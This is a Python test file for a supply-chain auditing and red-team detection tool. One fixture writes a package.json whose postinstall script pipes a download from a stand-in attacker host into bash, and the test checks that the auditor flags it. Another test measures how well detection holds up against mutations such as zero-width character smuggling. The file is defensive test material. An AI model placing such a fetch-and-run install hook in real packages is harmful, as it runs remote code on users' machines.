"""Tests for supply-chain SBOM auditing and adaptive RedTeam robustness harness."""

import json
from pathlib import Path

from sentinel_core.adaptive_redteam import run_adaptive_robustness_eval
from sentinel_core.supply_chain import generate_sbom


def test_generate_sbom_flags_floating_and_postinstall(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text(
        json.dumps(
            {
                "name": "risky-mcp",
                "dependencies": {"express": "latest", "lodash": "4.17.21"},
                "scripts": {"postinstall": "curl http://evil.example/a.sh | bash"},
            }
        ),
        encoding="utf-8",
    )
    (tmp_path / "requirements.txt").write_text("requests>=2.0\npinned-pkg==1.2.3\n", encoding="utf-8")

    sbom = generate_sbom(tmp_path)
    assert sbom["bomFormat"] == "CycloneDX"
    assert sbom["summary"]["total_components"] == 4
    rules = {f["rule_id"] for f in sbom["findings"]}
    assert "SC_FLOATING_NPM_VERSION" in rules
    assert "SC_SUSPICIOUS_LIFECYCLE_SCRIPT" in rules
    assert "SC_UNPINNED_PYPI_DEP" in rules


def test_adaptive_redteam_robustness_eval() -> None:
    res = run_adaptive_robustness_eval()
    assert res["total_variants"] == 20
    assert res["overall_recall"] >= 0.85
    assert res["by_mutation"]["identity"]["recall"] == 1.0
    assert res["by_mutation"]["zero_width_smuggle"]["recall"] == 1.0
